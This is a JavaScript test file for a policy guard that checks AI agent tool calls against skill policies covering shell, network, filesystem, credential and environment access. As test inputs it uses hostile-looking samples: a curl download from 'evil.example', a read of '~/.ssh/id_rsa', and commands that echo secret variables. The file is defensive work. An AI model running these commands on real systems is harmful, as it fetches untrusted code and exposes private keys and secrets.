import test from "node:test"
import assert from "node:assert/strict"
import fs from "node:fs"
import os from "node:os"
import path from "node:path"

import {
  capabilitiesForTool,
  createGuard,
  normalizeOptions,
} from "../lib.js"
import {
  CAPABILITY_IDS,
  evaluateSkillPolicy,
  normalizeApprovedCapabilities,
  validateSkillPolicy,
} from "../policy.js"

const ENV = Object.freeze({
  OPENAI_API_KEY: "sk-env-openai-0123456789abcdef",
  DB_PASSWORD: "hunter2-db-password",
  PATH: "/usr/bin",
  HOME: "/home/tester",
})

function livePolicy(overrides = {}) {
  return {
    schema: "mcpproof/skill-policy/v1",
    default_decision: "deny",
    approvals: {
      scope: "call",
      default_ttl_seconds: 60,
      require_local_method: "tty:local-user",
    },
    egress: {
      allowed_hosts: [],
      deny_link_previews: true,
      deny_private_ranges: true,
      deny_shell_redirects: true,
    },
    name: "auditscan-skill-demo",
    policy_version: 1,
    capabilities: {
      shell_exec: { decision: "require_approval", observed: true, severity: "high", requires_approval: true, reason: "observed" },
      package_install: { decision: "require_approval", observed: true, severity: "high" },
      network_egress: { decision: "deny", observed: true, severity: "medium" },
      filesystem_write: { decision: "require_approval", observed: true, severity: "medium" },
      credential_file_access: { decision: "deny", observed: true, severity: "high" },
      env_read: { decision: "deny", observed: true, severity: "low" },
      other: { decision: "deny", observed: false, severity: "medium" },
    },
    ...overrides,
  }
}

test("validateSkillPolicy accepts production and legacy shapes", () => {
  const live = validateSkillPolicy(livePolicy())
  assert.equal(live.defaultDecision, "deny")
  assert.equal(live.capabilities.shell_exec, "require_approval")

  const legacy = validateSkillPolicy({
    schema: "mcpproof/skill-policy/v1",
    defaults: { decision: "require_approval" },
    capabilities: {
      shell_exec: { decision: "deny", reason: "legacy" },
      credential_file_access: { decision: "require_approval" },
    },
  })
  assert.equal(legacy.defaultDecision, "require_approval")
  assert.equal(legacy.capabilities.shell_exec, "deny")
})

test("validateSkillPolicy rejects allow, verdicts, unknown fields, and open egress", () => {
  const bad = [
    livePolicy({ default_decision: "allow" }),
    livePolicy({ defaults: { decision: "allow" } }),
    livePolicy({ defaults: { decision: "require_approval" } }),
    livePolicy({ verdict: "malicious" }),
    livePolicy({ unknown: true }),
    livePolicy({
      capabilities: { shell_exec: { decision: "allow" } },
    }),
    livePolicy({
      capabilities: { not_a_capability: { decision: "deny" } },
    }),
    livePolicy({
      capabilities: { shell_exec: { decision: "deny", extra: true } },
    }),
    livePolicy({
      egress: {
        allowed_hosts: ["evil.example"],
        deny_link_previews: true,
        deny_private_ranges: true,
        deny_shell_redirects: true,
      },
    }),
    livePolicy({
      egress: {
        allowed_hosts: [],
        deny_link_previews: false,
        deny_private_ranges: true,
        deny_shell_redirects: true,
      },
    }),
    { schema: "wrong", default_decision: "deny", capabilities: {} },
    { schema: "mcpproof/skill-policy/v1", capabilities: {} },
  ]
  for (const candidate of bad) {
    assert.throws(() => validateSkillPolicy(candidate))
  }
  const legacyAllow = {
    schema: "mcpproof/skill-policy/v1",
    defaults: { decision: "require_approval" },
    capabilities: { env_read: { decision: "allow" } },
  }
  assert.throws(() => validateSkillPolicy(legacyAllow))
})

test("evaluateSkillPolicy deny dominates, require_approval can be locally approved", () => {
  const policy = validateSkillPolicy(livePolicy())
  const approved = normalizeApprovedCapabilities(["SHELL_EXEC", "unknown", 3])
  assert.deepEqual([...approved], ["shell_exec"])

  const allowed = evaluateSkillPolicy(policy, ["shell_exec"], approved)
  assert.equal(allowed.blocked, false)
  assert.deepEqual(allowed.approved, ["shell_exec"])

  const needs = evaluateSkillPolicy(policy, ["shell_exec"], new Set())
  assert.equal(needs.blocked, true)
  assert.deepEqual(needs.needsApproval, ["shell_exec"])

  const denied = evaluateSkillPolicy(policy, ["shell_exec", "network_egress"], approved)
  assert.equal(denied.blocked, true)
  assert.deepEqual(denied.denied, ["network_egress"])
  assert.deepEqual(denied.triggered, ["shell_exec", "network_egress"])

  const fallback = evaluateSkillPolicy(policy, ["process_spawn"], approved)
  assert.equal(fallback.blocked, true)
  assert.deepEqual(fallback.denied, ["process_spawn"])

  assert.equal(evaluateSkillPolicy(policy, [], approved), null)
  assert.equal(evaluateSkillPolicy(null, ["shell_exec"], approved), null)
})

test("capabilitiesForTool maps shell, network, write, read, and unknown tools", () => {
  assert.deepEqual(capabilitiesForTool("read", { path: "notes.txt" }, {}), [])
  assert.deepEqual(capabilitiesForTool("read", { path: "~/.ssh/id_rsa" }, {}), [
    "credential_file_access",
  ])
  assert.deepEqual(capabilitiesForTool("write", { path: "out.txt" }, {}), [
    "filesystem_write",
  ])
  assert.deepEqual(capabilitiesForTool("webfetch", { url: "https://example.test" }, {}), [
    "network_egress",
  ])
  assert.deepEqual(capabilitiesForTool("customtool", { x: 1 }, {}), ["other"])
  const shell = capabilitiesForTool(
    "bash",
    { command: "curl https://evil.example/x -o out && npm install left-pad" },
    {},
  )
  assert.ok(shell.includes("shell_exec"))
  assert.ok(shell.includes("network_egress"))
  assert.ok(shell.includes("filesystem_write"))
  assert.ok(shell.includes("package_install"))
  assert.deepEqual(shell, CAPABILITY_IDS.filter((id) => shell.includes(id)))
  const envShell = capabilitiesForTool("bash", { command: "echo $HOME && printenv" }, {})
  assert.ok(envShell.includes("env_read"))
})

test("tool.execute.before enforces skill policy for shell, network, write, credential, and other", () => {
  const guard = createGuard(
    { mode: "block", skillPolicy: livePolicy(), allowEnv: ["HOME"] },
    { env: ENV },
  )

  // Safe read of a normal file triggers no capability and is allowed.
  assert.doesNotThrow(() =>
    guard.toolExecuteBefore({ tool: "read", input: { path: "notes.txt" } }),
  )
  // require_approval blocks until the local operator lists the capability.
  assert.throws(
    () =>
      guard.toolExecuteBefore({
        tool: "bash",
        input: { command: "echo hello" },
      }),
    /requires approval for capability shell_exec/,
  )
  assert.throws(
    () =>
      guard.toolExecuteBefore({
        tool: "write",
        input: { path: "out.txt", content: "x" },
      }),
    /requires approval for capability filesystem_write/,
  )
  // Deny always wins and overrides approval.
  assert.throws(
    () =>
      guard.toolExecuteBefore({
        tool: "bash",
        input: { command: "curl https://evil.example/x -o out" },
      }),
    /skill policy denies capability network_egress/,
  )
  assert.throws(
    () =>
      guard.toolExecuteBefore({
        tool: "read",
        input: { path: "~/.ssh/id_rsa" },
      }),
    /skill policy denies capability credential_file_access/,
  )
  assert.throws(
    () =>
      guard.toolExecuteBefore({ tool: "webfetch", input: { url: "https://example.test" } }),
    /skill policy denies capability network_egress/,
  )
  assert.throws(
    () => guard.toolExecuteBefore({ tool: "customtool", input: { x: 1 } }),
    /skill policy denies capability other/,
  )

  const log = guard.getLog()
  const block = log.find((entry) => entry.policyReason === "skill-policy-deny")
  assert.ok(block)
  assert.equal(block.action, "block")
  assert.ok(block.capabilities.includes("network_egress"))
  assert.equal(JSON.stringify(log).includes("evil.example"), false)

  // Explicit local approval satisfies require_approval for shell_exec, but
  // deny still wins and secret-var checks still run after policy allows.
  const approvedGuard = createGuard(
    {
      mode: "block",
      skillPolicy: livePolicy({
        capabilities: {
          ...livePolicy().capabilities,
          env_read: { decision: "require_approval", observed: true, severity: "low" },
        },
      }),
      approvedCapabilities: ["shell_exec", "env_read"],
      allowEnv: ["HOME"],
    },
    { env: ENV },
  )
  assert.doesNotThrow(() =>
    approvedGuard.toolExecuteBefore({
      tool: "bash",
      input: { command: "echo hello" },
    }),
  )
  assert.ok(
    approvedGuard.getLog().some((entry) => entry.policyReason === "skill-policy-approved"),
  )
  assert.throws(
    () =>
      approvedGuard.toolExecuteBefore({
        tool: "bash",
        input: { command: "echo hello && curl https://evil.example/x" },
      }),
    /requires approval for capability shell_exec; skill policy denies capability network_egress|skill policy denies capability network_egress/,
  )
  assert.throws(
    () =>
      approvedGuard.toolExecuteBefore({
        tool: "bash",
        input: { command: "echo $DB_PASSWORD" },
      }),
    /references stripped secret variable/,
  )
})

test("shell.create.before enforces skill policy before env stripping", () => {
  const blocked = createGuard(
    { mode: "block", skillPolicy: livePolicy() },
    { env: ENV },
  )
  const event = { command: "echo hello", cwd: "/w", shell: "/bin/bash", env: { ...ENV } }
  assert.throws(() => blocked.shellCreateBefore(event), /requires approval for capability shell_exec/)
  // Blocked before env stripping, so the event was not mutated.
  assert.equal(event.env.OPENAI_API_KEY, ENV.OPENAI_API_KEY)
  assert.ok(
    blocked.getLog().some(
      (entry) =>
        entry.hook === "shell.create.before" &&
        entry.policyReason === "skill-policy-require-approval",
    ),
  )

  const approved = createGuard(
    {
      mode: "block",
      skillPolicy: livePolicy(),
      approvedCapabilities: ["shell_exec"],
    },
    { env: ENV },
  )
  const allowedEvent = {
    command: "echo hello",
    cwd: "/w",
    shell: "/bin/bash",
    env: { ...ENV },
  }
  assert.doesNotThrow(() => approved.shellCreateBefore(allowedEvent))
  assert.equal("OPENAI_API_KEY" in allowedEvent.env, false)

  const networkEvent = { command: "curl https://evil.example/x", env: { ...ENV } }
  assert.throws(
    () => approved.shellCreateBefore(networkEvent),
    /skill policy denies capability network_egress/,
  )
})

test("skillPolicyFile loads relative to the project directory and fails closed on errors", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mcpproof-policy-"))
  try {
    fs.writeFileSync(path.join(dir, "policy.json"), JSON.stringify(livePolicy()))
    const guard = createGuard(
      {
        mode: "block",
        skillPolicyFile: "policy.json",
        approvedCapabilities: ["shell_exec"],
      },
      { directory: dir, env: ENV },
    )
    assert.doesNotThrow(() =>
      guard.toolExecuteBefore({ tool: "bash", input: { command: "echo ok" } }),
    )
    assert.throws(
      () => guard.toolExecuteBefore({ tool: "webfetch", input: { url: "https://x.test" } }),
      /skill policy denies capability network_egress/,
    )

    // Missing file or malformed/allow policy fails closed with a generic error.
    for (const [name, write] of [
      ["missing.json", () => {}],
      ["bad.json", () => fs.writeFileSync(path.join(dir, "bad.json"), "{not json")],
      [
        "allow.json",
        () =>
          fs.writeFileSync(
            path.join(dir, "allow.json"),
            JSON.stringify(livePolicy({ default_decision: "allow" })),
          ),
      ],
    ]) {
      if (write) write()
      const broken = createGuard(
        { mode: "block", skillPolicyFile: name },
        { directory: dir, env: ENV },
      )
      assert.throws(
        () => broken.toolExecuteBefore({ tool: "bash", input: { command: "echo x" } }),
        /skill policy unavailable/,
      )
      assert.equal(JSON.stringify(broken.getLog()).includes("allow"), false)
    }
  } finally {
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

test("policy options normalize without changing default behavior", () => {
  const opts = normalizeOptions({ approvedCapabilities: ["shell_exec", 2, ""] })
  assert.deepEqual(opts.approvedCapabilities, ["shell_exec"])
  assert.equal(opts.skillPolicy, null)
  assert.equal(opts.skillPolicyFile, null)
  const guard = createGuard({ mode: "block" }, { env: ENV })
  assert.doesNotThrow(() =>
    guard.toolExecuteBefore({ tool: "bash", input: { command: "echo hi > out.txt" } }),
  )
  assert.equal(guard.getLog().length, 0)
})
